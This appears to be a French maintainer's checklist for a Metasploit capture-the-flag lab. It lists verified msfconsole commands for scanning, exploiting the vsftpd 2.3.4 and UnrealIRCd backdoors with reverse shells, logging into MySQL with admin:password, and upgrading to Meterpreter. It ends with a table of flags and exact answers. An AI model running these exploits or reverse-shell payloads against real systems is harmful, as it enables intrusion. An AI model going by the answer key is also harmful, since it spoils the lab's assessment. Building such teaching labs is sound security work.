# Checklist `msfconsole` — `ctf-metasploit`

Commandes à exécuter depuis le xterm étudiant (`msfconsole`), une fois l'instance de la box `ctf-metasploit`
lancée. **Toutes vérifiées** contre la vraie cible, avec un vrai Metasploit (`tools/ctf-debian-xterm:latest`,
Metasploit 6.4) et `ctf-metasploit-lab:0.2.0`, le 2026-12-03 — pas de commande non exécutée ni de résultat deviné.
À rejouer après toute modification de l'émulateur (`build/services/`), de l'image `ctf-debian-xterm`, ou une mise à
jour de Metasploit : une nouvelle version peut renommer un module ou changer le format d'une réponse (c'est déjà
arrivé ici deux fois, voir plus bas).

Remplacer `{{ box.main.host }}` par le nom donné par le panneau « Instance » de la plateforme (ou l'IP de la cible
en test local). `setg RHOSTS <hôte>` une fois en début de session évite de le répéter module par module.

## Reconnaissance

```
msf6 > use auxiliary/scanner/ssh/ssh_version
msf6 auxiliary(scanner/ssh/ssh_version) > set RHOSTS {{ box.main.host }}
msf6 auxiliary(scanner/ssh/ssh_version) > run
```
→ `SSH server version: SSH-2.0-OpenSSH_7.2p2 Ubuntu-4ubuntu2.10` (`service.version: 7.2p2`). ⚠️ Ce module mène un
vrai échange de clés (Metasploit 6.4) : une bannière seule ne suffit pas, d'où `paramiko` dans l'émulateur
(`build/services/ssh/server.py`, ajouté à l'étape 6 après un premier échec `Net::SSH::Disconnect`).

```
msf6 > use auxiliary/scanner/http/http_version
msf6 auxiliary(scanner/http/http_version) > run
```
→ `Apache/2.4.54`.

```
msf6 > use auxiliary/scanner/portscan/tcp
msf6 auxiliary(scanner/portscan/tcp) > set PORTS 1-10000
msf6 auxiliary(scanner/portscan/tcp) > run
```
→ 21, 22, 80, 3306, 6667 ouverts (6200 fermé tant que la porte dérobée vsftpd n'est pas déclenchée).

## FTP (vsftpd 2.3.4)

```
msf6 > use auxiliary/scanner/ftp/ftp_anonymous
msf6 auxiliary(scanner/ftp/ftp_anonymous) > run
```
→ `Anonymous Read-only access`. ⚠️ Module renommé depuis `auxiliary/scanner/ftp/anonymous` (avertissement affiché,
Metasploit redirige automatiquement) — le README du challenge le signale.

```
msf6 > search vsftpd 2.3.4
```
→ `exploit/unix/ftp/vsftpd_234_backdoor` (rang `excellent`).

```
msf6 > use exploit/unix/ftp/vsftpd_234_backdoor
msf6 exploit(unix/ftp/vsftpd_234_backdoor) > set PAYLOAD cmd/unix/reverse_python
msf6 exploit(unix/ftp/vsftpd_234_backdoor) > set LHOST eth0
msf6 exploit(unix/ftp/vsftpd_234_backdoor) > run -z
```
→ `Command shell session N opened`, `cat ~/flag.txt` donne le flag `ctf-metasploit-vsftpd-234`. Le payload par
défaut (`cmd/linux/http/.../meterpreter_reverse_tcp`) échoue (`LHOST` manquant, outils absents) — c'est pourquoi le
README documente `cmd/unix/reverse_python` explicitement.

## HTTP (dossier caché)

```
msf6 > use auxiliary/scanner/http/dir_scanner
msf6 auxiliary(scanner/http/dir_scanner) > run
```
→ `Found http://…/backup/` et `Found http://…/hidden/` (200 pour les deux ; seul `/hidden/` contient `flag.txt`).

## IRC (UnrealIRCd 3.2.8.1)

```
msf6 > search unrealircd
```
→ `exploit/unix/irc/unreal_ircd_3281_backdoor` (rang `excellent`). ⚠️ `nmap -sV` ne détecte que `UnrealIRCd`, sans
numéro de version — vérifié, le hint du challenge `irc-module` le précise pour ne pas induire en erreur.

```
msf6 > use exploit/unix/irc/unreal_ircd_3281_backdoor
msf6 exploit(unix/irc/unreal_ircd_3281_backdoor) > set PAYLOAD cmd/unix/reverse_python
msf6 exploit(unix/irc/unreal_ircd_3281_backdoor) > set LHOST eth0
msf6 exploit(unix/irc/unreal_ircd_3281_backdoor) > run -z
```
→ `The target appears to be vulnerable. UnrealIRCd detected after registration`, puis shell, `cat ~/flag.txt` donne
le flag `ctf-metasploit-unrealircd`.

Variante plus directe, Meterpreter dès l'exploit (pas d'étape `shell_to_meterpreter`) :
```
msf6 exploit(unix/irc/unreal_ircd_3281_backdoor) > set PAYLOAD cmd/unix/python/meterpreter/reverse_tcp
msf6 exploit(unix/irc/unreal_ircd_3281_backdoor) > run -z
...
msf6 > sessions -i -1 -C getuid
msf6 > sessions -i -1 -C "cat /home/irc/flag.txt"
```
→ `Server username: irc`, puis le flag.

## MySQL

```
msf6 > use auxiliary/scanner/mysql/mysql_login
msf6 auxiliary(scanner/mysql/mysql_login) > set USERNAME admin
msf6 auxiliary(scanner/mysql/mysql_login) > set PASSWORD password
msf6 auxiliary(scanner/mysql/mysql_login) > run
```
→ `Success: 'admin:password'`.

```
msf6 > use auxiliary/admin/mysql/mysql_sql
msf6 auxiliary(admin/mysql/mysql_sql) > set USERNAME admin
msf6 auxiliary(admin/mysql/mysql_sql) > set PASSWORD password
msf6 auxiliary(admin/mysql/mysql_sql) > set SQL select * from boutique.secrets
msf6 auxiliary(admin/mysql/mysql_sql) > run
```
→ les deux lignes de `boutique.secrets` (`api_key_paiement` = leurre, `flag` = flag du challenge `ctf-metasploit-mysql`).

`auxiliary/admin/mysql/mysql_enum` (même compte) : fonctionne aussi, donne `FILE Privilege` uniquement à `root`/
`mysql` (comptes locaux), jamais à `admin` — confirme l'absence de lecture de fichier via SQL.

## Post-exploitation

Depuis une session ouverte sur vsftpd ou UnrealIRCd (shell, pas déjà Meterpreter) :
```
msf6 > background
msf6 > use post/multi/manage/shell_to_meterpreter
msf6 post(multi/manage/shell_to_meterpreter) > set SESSION <id>
msf6 post(multi/manage/shell_to_meterpreter) > set PLATFORM_OVERRIDE python
msf6 post(multi/manage/shell_to_meterpreter) > set PAYLOAD_OVERRIDE python/meterpreter/reverse_tcp
msf6 post(multi/manage/shell_to_meterpreter) > run
```
→ nouvelle session `meterpreter python/linux`. `PLATFORM_OVERRIDE`/`PAYLOAD_OVERRIDE` sont nécessaires : sans eux,
Metasploit tente une évolution Linux native (`checkvm`, `enum_network` échouent ensuite avec « incompatible
session platform: unix » — la cible est un ensemble de scripts Python, pas un Linux « natif » au sens de ces
modules post-Linux ; sans intérêt pour ce challenge, à ne pas documenter aux étudiants).

## Réponses « à taper » (rappel, chaînes exactes)

| Challenge | Réponse |
|---|---|
| `ssh-version` | `OpenSSH 7.2p2` |
| `http-version` | `Apache/2.4.54` |
| `vsftpd-module` | `exploit/unix/ftp/vsftpd_234_backdoor` |
| `irc-module` | `exploit/unix/irc/unreal_ircd_3281_backdoor` |
| `mysql-module` | `auxiliary/scanner/mysql/mysql_login` |
| `shell-to-meterpreter` | `post/multi/manage/shell_to_meterpreter` |

`validation.flag` dans chaque `challenge.yml` ; comparaison exacte (`hmac.compare_digest`, espaces de bord
seulement retirés, voir `platform/web/app/play.py`) : respecter la casse et les barres `/`.
